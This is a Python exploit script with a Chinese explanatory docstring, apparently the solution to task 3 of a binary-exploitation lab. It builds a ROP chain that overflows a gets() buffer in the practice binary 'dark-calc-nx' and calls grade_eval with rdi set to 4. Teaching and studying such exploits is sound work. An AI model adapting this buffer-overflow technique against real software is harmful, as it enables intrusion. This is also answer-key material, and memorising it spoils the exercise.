#!/usr/bin/env python3
"""任务 3：构造 attack/dark-calc-nx 的 payload（ROP）。

思路
----
dark-calc-nx 是 non-PIE（.text 段永远加载在 0x400000），但栈既不可执行、
地址也随机。既然不能在栈上跑代码，就复用二进制里已有的代码片段
——这就是 ROP（返回导向编程）。

需要的 gadget 都在 __libc_csu_init（0x4019d0 ~ 0x401a34）里：

    0x401a33: 5f c3              pop rdi ; ret     <-- 从 "41 5f c3"
                                                        （pop r15; ret）中间错位切出来
    0x4018c7: c3                 ret               （只在需要调整栈对齐时使用）

目标是：

    0x401978:                    grade_eval        （要求 rdi == 4）

通过 gets() 写出的栈布局：

    [rbp-0x10] expression[16]  填充
    [rbp+0x00] saved rbp       填充
    [rbp+0x08] 返回地址         -> pop rdi ; ret
    +0x08                      4
    +0x10                      grade_eval
    +0x18                      main        （回到主循环，遇 EOF 后 exit(0)）

grade_eval 内部的 printf() 要求 call 指令执行时 rsp % 16 == 0
（x86-64 SysV ABI 规定函数入口处 rsp + 8 是 16 的倍数）。
如果 input() 返回时栈没对齐，就需要在链首多插一个 ret gadget 来错开 8 字节；
下面的常量是按本仓库实测结果设置的。
"""
import struct
import sys

POP_RDI_RET = 0x401A33
RET = 0x4018C7
GRADE_EVAL = 0x401978
MAIN = 0x4019B4

NEED_ALIGN_RET = False        # 若 grade_eval 崩在 printf 里，把它改成 True

payload = b"A" * 0x10                     # 填满 expression[16]
payload += b"B" * 0x8                     # 覆盖 saved rbp
if NEED_ALIGN_RET:
    payload += struct.pack("<Q", RET)     # 只用于把 rsp 再挪 8 字节
payload += struct.pack("<Q", POP_RDI_RET)  # 新的返回地址：pop rdi ; ret
payload += struct.pack("<Q", 4)           # rdi = 4
payload += struct.pack("<Q", GRADE_EVAL)  # ret 跳进 grade_eval
payload += struct.pack("<Q", MAIN)        # grade_eval 返回后回到 main
payload += b"\n"

sys.stdout.buffer.write(payload)
